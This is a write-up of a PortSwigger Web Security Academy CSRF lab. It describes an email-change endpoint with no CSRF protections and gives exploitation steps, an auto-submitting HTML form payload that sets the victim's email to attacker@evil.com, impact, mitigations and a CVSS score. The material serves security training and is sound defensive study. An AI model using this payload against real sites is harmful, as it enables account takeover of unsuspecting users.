# Title: Cross-Site Request Forgery (CSRF) in Email Change Functionality with No Defenses

**Lab URL:** https://portswigger.net/web-security/csrf/lab-no-defenses

## Description

The application's email change functionality is vulnerable to Cross-Site Request Forgery (CSRF). The endpoint does not implement any CSRF protection mechanisms — no CSRF tokens, no SameSite cookie attributes, and no Referer/Origin header validation.

The legitimate email change request is a simple POST:

```
POST /my-account/change-email HTTP/1.1
Content-Type: application/x-www-form-urlencoded

email=user@example.com
```

An attacker can craft a malicious HTML page that automatically submits this form when a logged-in victim visits it, changing the victim's email address without their knowledge.

## Steps to Exploit

1. Log in with the provided credentials (`wiener:peter`).
2. Navigate to the account page and observe the email change functionality.
3. Intercept the email change request in Burp Suite and confirm no CSRF token is present.
4. Go to the exploit server and create the following HTML payload.
5. Click **Deliver exploit to victim**.
6. Observe that the victim's email address is changed.

## Proof of Concept

**Malicious HTML page:**

```html
<form method="POST" action="https://TARGET.web-security-academy.net/my-account/change-email">
    <input type="hidden" name="email" value="attacker@evil.com">
</form>
<script>
    document.forms[0].submit();
</script>
```

When the victim visits this page, the form is automatically submitted, changing their email.

## Impact

- Unauthorized modification of user account settings.
- Account takeover via email change followed by password reset.
- Actions performed on behalf of the victim without their consent.
- Loss of integrity and user trust.

## Mitigation / Remediation

1. Implement anti-CSRF tokens for all state-changing requests.
2. Set `SameSite=Strict` or `SameSite=Lax` on session cookies.
3. Validate the `Origin` and `Referer` headers on state-changing requests.
4. Require re-authentication for sensitive account changes.

## CVSS Score

**CVSS v3.1 Score: 6.5 (Medium)**

**Vector:** `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:N/I:H/A:N`

### CVSS Justification

| Metric | Value | Rationale |
|---|---|---|
| Attack Vector | Network | Exploitable remotely via a crafted web page |
| Attack Complexity | Low | No special conditions required |
| Privileges Required | None | Attacker does not need an account |
| User Interaction | Required | Victim must visit the malicious page while logged in |
| Scope | Unchanged | Impact remains within the application |
| Confidentiality Impact | None | No data is disclosed |
| Integrity Impact | High | Victim's account email is changed without consent |
| Availability Impact | None | No service disruption |
